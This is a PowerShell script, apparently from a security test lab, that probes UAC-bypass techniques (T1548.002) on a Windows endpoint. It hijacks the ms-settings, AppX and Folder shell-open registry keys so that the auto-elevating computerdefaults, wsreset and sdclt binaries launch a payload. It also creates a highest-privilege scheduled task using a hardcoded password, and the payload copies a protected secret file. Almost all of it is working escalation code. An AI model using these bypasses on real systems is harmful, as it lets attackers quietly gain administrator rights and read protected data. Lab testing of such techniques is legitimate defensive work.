# VSCT Lab — T1548.002 vehicle probe (runs in a MEDIUM, UAC-filtered context
# on win-ep-1 via secondary logon). Tests several auto-elevation vehicles and
# records, for each, whether a high-integrity payload proof was produced.
$ErrorActionPreference = 'Continue'
$out = 'C:\Users\labadmin\bypass-probe.txt'
$pay = 'C:\Users\labadmin\vsct-payload.cmd'
$hproof = 'C:\Users\labadmin\vsct-payload-proof.txt'
Remove-Item $out, $hproof -ErrorAction SilentlyContinue

'== medium probe start; own context:' | Out-File $out -Encoding ascii
(whoami /groups | Select-String 'Mandatory Label').Line | Out-File $out -Append -Encoding ascii

$cmdPay = @'
whoami /groups > C:\Users\labadmin\vsct-payload-proof.txt
type C:\vsct\protected\secret.txt >> C:\Users\labadmin\vsct-payload-proof.txt
'@
Set-Content -Path $pay -Value $cmdPay -Encoding ASCII

function Probe-Hijack {
  param([string]$Name, [string]$KeyPath, [string]$Exe, [string[]]$ExtraArgs)
  ('---- candidate: ' + $Name) | Out-File $out -Append -Encoding ascii
  if ($KeyPath) {
    New-Item -Path $KeyPath -Force | Out-Null
    Set-ItemProperty -Path $KeyPath -Name '(Default)' -Value $pay
    New-ItemProperty -Path $KeyPath -Name 'DelegateExecute' -Value '' -PropertyType String -Force | Out-Null
  }
  Remove-Item $hproof -ErrorAction SilentlyContinue
  if ($ExtraArgs) { Start-Process -FilePath $Exe -ArgumentList $ExtraArgs } else { Start-Process -FilePath $Exe }
  Start-Sleep -Seconds 8
  ('   proof: ' + (Test-Path $hproof)) | Out-File $out -Append -Encoding ascii
  if (Test-Path $hproof) {
    $lab = (Get-Content $hproof -ErrorAction SilentlyContinue | Select-String 'Mandatory Label').Line
    ('   label: ' + $lab) | Out-File $out -Append -Encoding ascii
  }
}

Probe-Hijack -Name 'c1 computerdefaults + ms-settings key' `
  -KeyPath 'HKCU:\Software\Classes\ms-settings\Shell\Open\command' `
  -Exe 'C:\Windows\System32\computerdefaults.exe'

Probe-Hijack -Name 'c2 wsreset + AppX key' `
  -KeyPath 'HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2\Shell\open\command' `
  -Exe 'C:\Windows\System32\wsreset.exe'

Probe-Hijack -Name 'c3 sdclt + Folder handler' `
  -KeyPath 'HKCU:\Software\Classes\Folder\shell\open\command' `
  -Exe 'C:\Windows\System32\sdclt.exe'

'---- candidate: c4 schtasks /rl HIGHEST from medium' | Out-File $out -Append -Encoding ascii
Remove-Item $hproof -ErrorAction SilentlyContinue
$sc = schtasks /create /tn vsct-med-task /tr "C:\Users\labadmin\vsct-payload.cmd" /sc once /st 00:00 /f /rl HIGHEST /ru WIN-EP-1\labadmin /rp 'LabAdmin#2026' 2>&1 | Out-String
('   create: ' + (($sc -replace "`r?`n", ' | ').Trim())) | Out-File $out -Append -Encoding ascii
$sr = schtasks /run /tn vsct-med-task 2>&1 | Out-String
('   run: ' + (($sr -replace "`r?`n", ' | ').Trim())) | Out-File $out -Append -Encoding ascii
Start-Sleep -Seconds 10
('   proof: ' + (Test-Path $hproof)) | Out-File $out -Append -Encoding ascii
if (Test-Path $hproof) {
  $lab = (Get-Content $hproof -ErrorAction SilentlyContinue | Select-String 'Mandatory Label').Line
  ('   label: ' + $lab) | Out-File $out -Append -Encoding ascii
}
schtasks /delete /tn vsct-med-task /f 2>&1 | Out-Null

'---- cleanup' | Out-File $out -Append -Encoding ascii
foreach ($k in @('HKCU:\Software\Classes\ms-settings',
                 'HKCU:\Software\Classes\AppX82a6gwre4fdg3bt635tn5ctqjf8msdd2',
                 'HKCU:\Software\Classes\Folder')) {
  Remove-Item -Path $k -Recurse -Force -ErrorAction SilentlyContinue
}
Get-Process computerdefaults, wsreset, sdclt -ErrorAction SilentlyContinue | Stop-Process -Force
'== probe done' | Out-File $out -Append -Encoding ascii
